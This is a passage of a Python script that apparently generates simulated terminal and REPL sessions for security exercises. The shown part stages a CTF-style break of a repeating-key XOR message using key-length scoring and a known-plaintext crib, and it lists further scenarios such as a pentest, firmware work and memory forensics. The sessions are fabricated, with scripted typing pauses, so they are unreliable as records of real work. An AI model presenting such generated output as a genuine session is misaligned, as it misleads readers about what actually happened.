    txt = (f"From: ops@{w.dom}\nTo: night-desk@{w.dom}\nSubject: rotation\n\n"
           "The badge printer is back. Please stop using the spare key under\nthe plant, everybody knows about the plant.\n\n"
           f"New vault phrase until Friday:\n{flag2}\n").encode()
    enc = bytes(x ^ key[i % len(key)] for i, x in enumerate(txt))
    sh.cd("cd ../mailbag", "~/ctf/crypto/mailbag")
    sh.cmd("file mail.enc && xxd mail.enc | head -12", (1, 3))
    sh.out("mail.enc: data")
    hexd(sh, enc[:192])
    sh.cmd("# bytes all low. smells like xor with ascii on ascii", (6, 13))
    repl()
    py("ct = open('mail.enc', 'rb').read()")
    py("len(ct)", str(len(enc)), (.8, 2))
    py("def score(k): return sum(a == b for a, b in zip(ct, ct[k:])) / (len(ct) - k)", think=(3, 8))
    py("", pr=D, think=(.3, .8))
    sc = [(round(sum(x == y for x, y in zip(enc, enc[k:])) / (len(enc) - k), 3), k) for k in range(1, 30)]
    py("sorted(((round(score(k), 3), k) for k in range(1, 30)), reverse=True)[:6]", str(sorted(sc, reverse=True)[:6]))
    py(f"# multiples of {len(key)}", think=(4, 9))
    crib = b"From: ops@"
    py("bytes(a ^ b for a, b in zip(ct, b'From: ops@'))", repr(bytes(x ^ y for x, y in zip(enc, crib))), (4, 9))
    py(f"key = {key!r}")
    py(f"print(bytes(x ^ key[i % {len(key)}] for i, x in enumerate(ct)).decode())", txt.decode())
    py("exit", think=(5, 10))
    sh.echo_note(f"mailbag: repeating xor, key {key.decode()}, crib From:", "../notes.md")
    sh.cd("cd ..", "~/ctf/crypto")
    sh.show_notes()


def pentest(sh, w):
    web(sh, w)
    domain(sh, w)


CLASSIC = {
    "pentest": (pentest, "from a network scan to a web server to a Windows domain"),
    "firmware": (firmware, "taking router firmware apart and running it in an emulator"),
    "capture": (capture, "finding a beacon in a packet capture"),
    "incident": (incident, "triage of a compromised Linux web server"),
    "fuzzing": (fuzzing, "fuzzing a C parser, reading the crash, fixing the bug"),
    "cluster": (cluster, "read-only security review of a Kubernetes cluster"),
    "memory": (memory, "hunting for a loader in a Windows memory image"),
    "puzzles": (puzzles, "solving crypto puzzles in Python, with real maths"),
}
